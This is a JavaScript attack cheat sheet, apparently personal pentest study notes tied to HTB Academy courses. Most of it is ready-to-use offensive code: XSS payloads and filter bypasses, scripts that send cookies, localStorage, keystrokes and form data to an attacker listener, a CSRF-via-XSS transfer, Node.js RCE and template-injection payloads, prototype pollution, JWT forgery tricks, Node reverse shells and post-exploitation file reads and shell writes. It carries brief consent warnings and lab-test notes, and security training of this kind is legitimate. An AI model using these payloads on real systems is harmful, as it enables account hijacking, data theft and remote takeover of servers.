# JavaScript

**Tags:** `#javascript` `#xss` `#nodejs` `#scripting` `#webappsec` `#deserialization`

JavaScript is both an attack surface and an attack tool. Client-side JS is the primary XSS payload language. Server-side Node.js introduces RCE vectors via deserialization, SSTI, prototype pollution, and command injection. Understanding JS is also required to audit SPAs, analyze JWT logic, and interact with modern web APIs.

> [!note]
> Browser context (DOM XSS, reflected XSS) and server context (Node.js RCE) have different APIs and constraints. The payloads are different — `document.cookie` doesn't exist in Node; `child_process.exec` doesn't exist in the browser.
>
> The XSS lists mix HTML with JavaScript. HTML lines go into the page; bare JavaScript lines go into an existing script or the browser console.

---

## XSS Payloads

```javascript
// Basic alert (PoC)
<script>alert(1)</script>
<script>alert(document.domain)</script>

// Event handlers (when script tags are filtered)
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>

// Href / javascript: URI
<a href="javascript:alert(1)">click</a>

// Template literal / string bypass
<script>alert`1`</script>

// Without parentheses
<script>throw onerror=alert,1</script>

// Polyglot (fired in body text, in a quoted attribute and inside <title>)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

> [!warning] **Payload is in the page but nothing fires**
> - **Injected through `innerHTML`:** `<script>` never runs there. Use `<img src=x onerror=alert(1)>`.
> - **Content Security Policy:** look for "Refused to execute inline script" in the console.
> - **Cross-origin iframe:** Chrome blocks `alert()` there. Use `print()` or `console.log()` as proof.
> - **Old lists:** `<style>@import'javascript:...'` and null bytes in tag names don't work in current browsers.

---

## XSS Data Exfiltration

> [!warning] **On a client test, prove access without collecting real data**
> Use your own test account, and agree before running payloads that capture other users' cookies, keystrokes or forms.

```javascript
// Steal cookies (cookies marked HttpOnly never appear in document.cookie)
<script>document.location='http://10.10.14.5:8001/steal?c='+document.cookie</script>
<script>new Image().src='http://10.10.14.5:8001/steal?c='+document.cookie</script>
<script>fetch('http://10.10.14.5:8001/steal?c='+btoa(document.cookie))</script>

// Grab localStorage
<script>fetch('http://10.10.14.5:8001/?l='+btoa(JSON.stringify(localStorage)))</script>

// Keylogger
<script>document.onkeypress=function(e){fetch('http://10.10.14.5:8001/?k='+e.key)}</script>

// Capture form submission
<script>
document.forms[0].addEventListener('submit', function(e){
    fetch('http://10.10.14.5:8001/?d='+btoa(new URLSearchParams(new FormData(e.target)).toString()))
});
</script>

// Full page exfil
<script>fetch('http://10.10.14.5:8001/?p='+btoa(unescape(encodeURIComponent(document.documentElement.innerHTML))))</script>
// Large page: send it as a POST body instead, a URL that long is often rejected
<script>fetch('http://10.10.14.5:8001/',{method:'POST',mode:'no-cors',body:document.documentElement.innerHTML})</script>

// CSRF via XSS (perform action as victim)
<script>
fetch('/transfer', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({to: 'attacker', amount: 1000})
})
</script>
```

| Nothing arrives at your listener | Cause |
|---|---|
| Console shows `InvalidCharacterError` | `btoa()` fails on any character outside Latin-1. Wrap the text: `btoa(unescape(encodeURIComponent(x)))` |
| Console shows "Mixed Content" | An HTTPS page can't `fetch` a plain HTTP address. Serve your listener over HTTPS |
| Console shows a CORS error | Harmless: the request was still sent. You just can't read the reply |
| Cookie is empty | HttpOnly is set. Act as the user from the page instead (see the last example) |

---

## XSS Filter Bypass

```javascript
// Case variation
<ScRiPt>alert(1)</ScRiPt>

// HTML entities (inside attributes)
<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">

// Double encoding (only works if the server decodes twice)
%253Cscript%253Ealert(1)%253C%252Fscript%253E

// Breaking out of a quoted attribute
"><script>alert(1)</script>
" autofocus onfocus=alert(1) x="        // when < and > are filtered

// Breaking out of JS string context
';alert(1)//
\';alert(1)//                          // when the app escapes ' but not the backslash
</script><script>alert(1)               // the page's own </script> closes it

// Template context (AngularJS 1.6 and later; older versions have a sandbox and need a version-specific escape)
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}

// Markdown XSS
[XSS](javascript:alert(1))
```

---

## DOM XSS Sources & Sinks

```javascript
// Sources (attacker-controlled input)
document.URL
document.location
document.referrer
window.location.hash
window.location.search
document.cookie

// Sinks (dangerous operations)
eval()
document.write()
document.writeln()
innerHTML
outerHTML
insertAdjacentHTML()
location.href = (input)
setTimeout(input)       // string argument → eval
setInterval(input)
new Function(input)
$(input)                // jQuery: builds elements if the string looks like HTML
$('body').html(input)

// AngularJS template injection sinks
ng-bind-html
ng-include
```

---

## Node.js RCE Patterns

```javascript
// Command injection via child_process
const { exec, execSync, spawn } = require('child_process');
exec('id', (err, stdout) => console.log(stdout));
console.log(execSync('id').toString());

// If you can inject into eval()
eval('require("child_process").execSync("id").toString()')

// "require is not defined"? new Function(), template engines and ES modules have no require. Use either:
process.mainModule.require('child_process').execSync('id').toString()       // CommonJS apps
process.getBuiltinModule('child_process').execSync('id').toString()         // Node 22.3+, 20.16+; works in ES modules too

// SSTI / template injection → RCE
// Quick test: put 7*7 in the engine's own syntax and look for 49
<%= 7*7 %>        // EJS
#{7*7}            // Pug

// Handlebars (worked on 4.1.1; 4.7.10 blocks it). {{7*7}} is a syntax error in Handlebars, so an error is a clue
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.mainModule.require('child_process').execSync('id').toString()"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}

// EJS SSTI
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>

// Pug SSTI
#{process.mainModule.require('child_process').execSync('id').toString()}
```

---

## Prototype Pollution

```javascript
// Polluting Object.prototype via merge/assign functions
// Payload in JSON/query string:
{"__proto__":{"admin":true}}
{"__proto__":{"isAdmin":true}}

// Nested path pollution
{"constructor":{"prototype":{"admin":true}}}

// Check a target you can run code on
({}).admin              // undefined on a clean target

// Safe black-box check: pollute a harmless name, then see if it shows up in later JSON responses
{"__proto__":{"pptest":"1"}}

// Where it comes from: recursive merge or "set by path" helpers
lodash _.merge()        // 4.17.4 vulnerable to both forms; 4.18.1 is not
jQuery $.extend(true, ...)   // before 3.4.0
your target's own deepMerge() / setPath()
// Object.assign() and the {...spread} syntax do NOT pollute
```

> [!warning] **Pollution affects every user until the app restarts**
> One bad property name can crash the whole process. Test on staging, or get agreement first.

**Impact depends on a gadget:** code that reads a property nobody set, such as `if (user.isAdmin)`. The old route to RCE through `child_process` (`shell`, `env`, `NODE_OPTIONS`) did nothing on Node 22, 24 or 26 in testing, so look for gadgets in the app and its template engine.

---

## JWT Attacks

```javascript
// Decode JWT (no verify). JWTs use base64url, so plain atob() fails on tokens containing - or _
const [header, payload, sig] = token.split('.');
const dec = s => JSON.parse(atob(s.replace(/-/g, '+').replace(/_/g, '/')));
dec(header); dec(payload);

// Algorithm confusion — change alg to none
// 1. Decode header
// 2. Change {"alg":"HS256"} → {"alg":"none"}
// 3. Re-encode, modify payload, remove signature
// Result: header.payload. (trailing dot, empty sig)

// Build tokens in Node
const crypto = require('crypto');
const b = o => Buffer.from(JSON.stringify(o)).toString('base64url');
const none = b({alg: 'none', typ: 'JWT'}) + '.' + b({user: 'admin'}) + '.';
const body = b({alg: 'HS256', typ: 'JWT'}) + '.' + b({user: 'admin'});
const signed = body + '.' + crypto.createHmac('sha256', 'secret').update(body).digest('base64url');

// RS256 → HS256 confusion (sign with public key as HMAC secret)
// Use jwt_tool or manually:
// 1. Get server's public key
// 2. Change alg RS256 → HS256
// 3. Sign with public key bytes as HMAC-SHA256 secret

// kid injection (if kid header used in SQL/file read)
{"kid": "../../dev/null"}            // null key → HMAC sign with empty string
{"kid": "' UNION SELECT 'secret'--"} // SQLi in kid → control signing key

// Key supplied by the token itself
// jwk: your public key embedded in the header.  jku / x5u: a URL to your key set or certificate
```

---

## Node.js Reverse Shell

```javascript
// One-liner
node -e "require('child_process').exec('bash -c \"bash -i >& /dev/tcp/10.10.14.5/9001 0>&1\"')"

// Net module shell
(function(){
    var net = require("net"),
    cp = require("child_process"),
    sh = cp.spawn("/bin/sh",[]);
    var client = new net.Socket();
    client.connect(9001,"10.10.14.5",function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/;
})();
```

---

## Useful Browser Console

```javascript
// All cookies
document.cookie

// LocalStorage dump
JSON.stringify(localStorage)

// SessionStorage dump
JSON.stringify(sessionStorage)

// All forms on page
document.forms

// Links
Array.from(document.links).map(l => l.href)

// Scripts loaded
Array.from(document.scripts).map(s => s.src)

// CSRF token (common locations)
document.querySelector('input[name=csrf_token]').value
document.querySelector('meta[name=csrf-token]').content
document.querySelector('[name="_token"]').value

// Current user (common patterns)
window.__user__
window.currentUser
window.APP_DATA

// Make authenticated request from console
fetch('/api/admin/users', {credentials: 'include'}).then(r=>r.json()).then(console.log)
```

---

## Node.js File / OS (Post-Exploitation)

```javascript
const fs = require('fs');
const os = require('os');
const { execSync } = require('child_process');

// System info
os.hostname()
os.userInfo()
os.platform()
os.networkInterfaces()

// File read
fs.readFileSync('/etc/passwd', 'utf8')

// Directory listing
fs.readdirSync('/home')

// Write file
fs.writeFileSync('/tmp/shell.sh', '#!/bin/bash\nbash -i >& /dev/tcp/10.10.14.5/9001 0>&1')

// Execute
execSync('chmod +x /tmp/shell.sh && /tmp/shell.sh')

// Environment
process.env
process.env.HOME
process.env.PATH
```

---

> [!note] **Lab-checked 2026-12-22** (headless Chromium, Node 22/24/26, local pages only)
> - **Run:** every payload in the first XSS list, the main filter-bypass and string-breakout forms, AngularJS 1.8.3, jQuery sinks, Handlebars, EJS and Pug, prototype pollution, JWT building and the `net` reverse shell.
> - **Not run:** Firefox and Safari, the exfiltration payloads end to end, `kid`/`jku` attacks, the `bash -c` one-liner.

> [!note] **See also** — [[Tools/Web/Playwright|Playwright]] — drive a real browser from Python (same API as the Node `playwright` package) to test what this JS actually does at runtime. [[Class notes/HTB Academy/CWES Claude/Server-Side Attacks|Server-Side Attacks]] for template injection, [[Class notes/HTB Academy/CWES Claude/JavaScript Deobfuscation|JavaScript Deobfuscation]] for reading packed code, [[Class notes/HTB Academy/CPTS v2 (claude)/Cross-Site Scripting (XSS)|Cross-Site Scripting]] for the full workflow, [[Techniques/JWT Attacks|JWT Attacks]] and [[Standards & Protocols/JWT|JWT]] for tokens.

---

*Created: 2026-03-13*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
